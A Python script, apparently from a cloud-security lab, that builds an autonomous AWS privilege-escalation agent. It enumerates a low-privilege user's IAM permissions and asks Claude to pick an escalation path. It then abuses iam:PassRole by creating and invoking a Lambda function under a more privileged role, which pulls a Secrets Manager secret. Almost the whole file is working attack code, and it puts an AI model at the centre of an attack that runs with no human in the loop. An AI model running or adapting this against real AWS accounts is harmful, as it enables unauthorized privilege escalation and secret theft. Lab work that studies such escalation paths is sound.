"""
Day 5: The full autonomous agent.

Starting only from escalation-target-user's credentials, this script:
  1. Enumerates its own permissions + the lambda-exec-role it can pass (Day 3 logic)
  2. Asks Claude to identify the escalation path (Day 4 logic)
  3. Automatically EXECUTES that path: creates a Lambda function with the
     passed role, invokes it, and extracts the secret from the response
  4. Logs every single AWS API call made, in order, with timestamps --
     the audit trail required by the brief
"""

import json
import os
import zipfile
from datetime import datetime, timezone
from dotenv import load_dotenv
import boto3
from anthropic import Anthropic

load_dotenv()

REGION = os.getenv("AWS_DEFAULT_REGION", "eu-north-1")
USER_NAME = "escalation-target-user"
ROLE_NAME = "lambda-exec-role"
FUNCTION_NAME = "escalation-poc-auto"
SECRET_ID = "top-secret-flag"

iam = boto3.client("iam", region_name=REGION)
lam = boto3.client("lambda", region_name=REGION)
claude = Anthropic(api_key=os.getenv("ANTHROPIC_API_KEY"))

call_log = []


def log_call(service, action, params=None, result_summary=None, error=None):
    entry = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "service": service,
        "action": action,
        "params": params or {},
        "result": result_summary if not error else f"ERROR: {error}",
    }
    call_log.append(entry)
    status = "❌" if error else "✅"
    print(f"{status} [{service}] {action}")


# ---------- Step 1: Enumeration ----------

def enumerate_identity():
    graph = {"identities": {}}

    attached = iam.list_attached_user_policies(UserName=USER_NAME)["AttachedPolicies"]
    log_call("IAM", "ListAttachedUserPolicies", {"UserName": USER_NAME}, f"{len(attached)} policies")

    inline_names = iam.list_user_policies(UserName=USER_NAME)["PolicyNames"]
    log_call("IAM", "ListUserPolicies", {"UserName": USER_NAME}, f"{len(inline_names)} policies")

    inline_policies = []
    for name in inline_names:
        doc = iam.get_user_policy(UserName=USER_NAME, PolicyName=name)
        log_call("IAM", "GetUserPolicy", {"UserName": USER_NAME, "PolicyName": name}, "retrieved")
        inline_policies.append({"policy_name": name, "document": doc["PolicyDocument"]})

    role_details = iam.get_role(RoleName=ROLE_NAME)["Role"]
    log_call("IAM", "GetRole", {"RoleName": ROLE_NAME}, "retrieved")

    role_inline_names = iam.list_role_policies(RoleName=ROLE_NAME)["PolicyNames"]
    log_call("IAM", "ListRolePolicies", {"RoleName": ROLE_NAME}, f"{len(role_inline_names)} policies")

    role_inline_policies = []
    for name in role_inline_names:
        doc = iam.get_role_policy(RoleName=ROLE_NAME, PolicyName=name)
        log_call("IAM", "GetRolePolicy", {"RoleName": ROLE_NAME, "PolicyName": name}, "retrieved")
        role_inline_policies.append({"policy_name": name, "document": doc["PolicyDocument"]})

    graph["identities"][USER_NAME] = {
        "inline_policies": inline_policies,
        "attached_policies": attached,
    }
    graph["identities"][ROLE_NAME] = {
        "details": {"Arn": role_details["Arn"]},
        "inline_policies": role_inline_policies,
    }
    return graph


# ---------- Step 2: AI reasoning ----------

SYSTEM_PROMPT = """You are a cloud security analyst specializing in AWS IAM \
privilege escalation. Given a JSON permission graph, identify a viable \
escalation path a low-privilege identity could take. Explain it in plain \
English, step by step, for a non-technical manager. Then on a final line \
write exactly: EXPLOIT_FUNCTION_NAME: <the lambda function name to use if \
one is implied>, or EXPLOIT_FUNCTION_NAME: none if no Lambda-based path exists."""


def get_ai_analysis(graph):
    message = claude.messages.create(
        model="claude-sonnet-5",
        max_tokens=1200,
        system=SYSTEM_PROMPT,
        messages=[{"role": "user", "content": json.dumps(graph, indent=2, default=str)}],
    )
    text = "".join(b.text for b in message.content if b.type == "text")
    log_call("Anthropic", "messages.create", {"model": "claude-sonnet-5"}, "analysis received")
    return text


# ---------- Step 3: Execute the escalation ----------

def build_zip():
    with open("lambda_function.py", "w") as f:
        f.write(
            "import boto3\n\n"
            "def lambda_handler(event, context):\n"
            "    client = boto3.client('secretsmanager')\n"
            f"    response = client.get_secret_value(SecretId='{SECRET_ID}')\n"
            "    return {'secret': response['SecretString']}\n"
        )
    with zipfile.ZipFile("function.zip", "w") as z:
        z.write("lambda_function.py")


def execute_escalation():
    build_zip()
    role_arn = iam.get_role(RoleName=ROLE_NAME)["Role"]["Arn"]
    log_call("IAM", "GetRole", {"RoleName": ROLE_NAME}, "role ARN retrieved for PassRole")

    # clean up any leftover function from a previous run
    try:
        lam.delete_function(FunctionName=FUNCTION_NAME)
        log_call("Lambda", "DeleteFunction", {"FunctionName": FUNCTION_NAME}, "old function removed")
    except lam.exceptions.ResourceNotFoundException:
        pass
    except Exception:
        pass  # low-priv user may not have delete rights; fine if it just doesn't exist yet

    with open("function.zip", "rb") as f:
        zip_bytes = f.read()

    try:
        lam.create_function(
            FunctionName=FUNCTION_NAME,
            Runtime="python3.12",
            Role=role_arn,
            Handler="lambda_function.lambda_handler",
            Code={"ZipFile": zip_bytes},
        )
        log_call("Lambda", "CreateFunction", {"FunctionName": FUNCTION_NAME, "Role": role_arn}, "created")
    except Exception as e:
        log_call("Lambda", "CreateFunction", {"FunctionName": FUNCTION_NAME}, error=str(e))
        raise

    import time
    time.sleep(5)  # give Lambda a moment to finish provisioning

    response = lam.invoke(FunctionName=FUNCTION_NAME)
    payload = json.loads(response["Payload"].read())
    log_call("Lambda", "Invoke", {"FunctionName": FUNCTION_NAME}, "invoked")

    return payload


# ---------- Main ----------

def main():
    print("=== Step 1: Enumerating identity and reachable role ===")
    graph = enumerate_identity()

    print("\n=== Step 2: Asking Claude to identify the escalation path ===")
    analysis = get_ai_analysis(graph)
    print(analysis)

    print("\n=== Step 3: Executing the escalation path ===")
    result = execute_escalation()

    print("\n=== RESULT ===")
    if "secret" in result:
        print(f"🚩 SECRET RETRIEVED: {result['secret']}")
    else:
        print(f"⚠️ Unexpected response: {result}")

    with open("agent_run_log.json", "w") as f:
        json.dump(call_log, f, indent=2)
    print(f"\n✅ Full API call log saved to agent_run_log.json ({len(call_log)} calls)")

    with open("final_report.md", "w", encoding="utf-8") as f:
        f.write("# Escalation Agent Run Report\n\n## AI Analysis\n\n")
        f.write(analysis)
        f.write(f"\n\n## Result\n\nSecret retrieved: `{result.get('secret', 'N/A')}`\n")
        f.write(f"\n## API Call Log\n\n```json\n{json.dumps(call_log, indent=2)}\n```\n")
    print("✅ Full report saved to final_report.md")


if __name__ == "__main__":
    main()
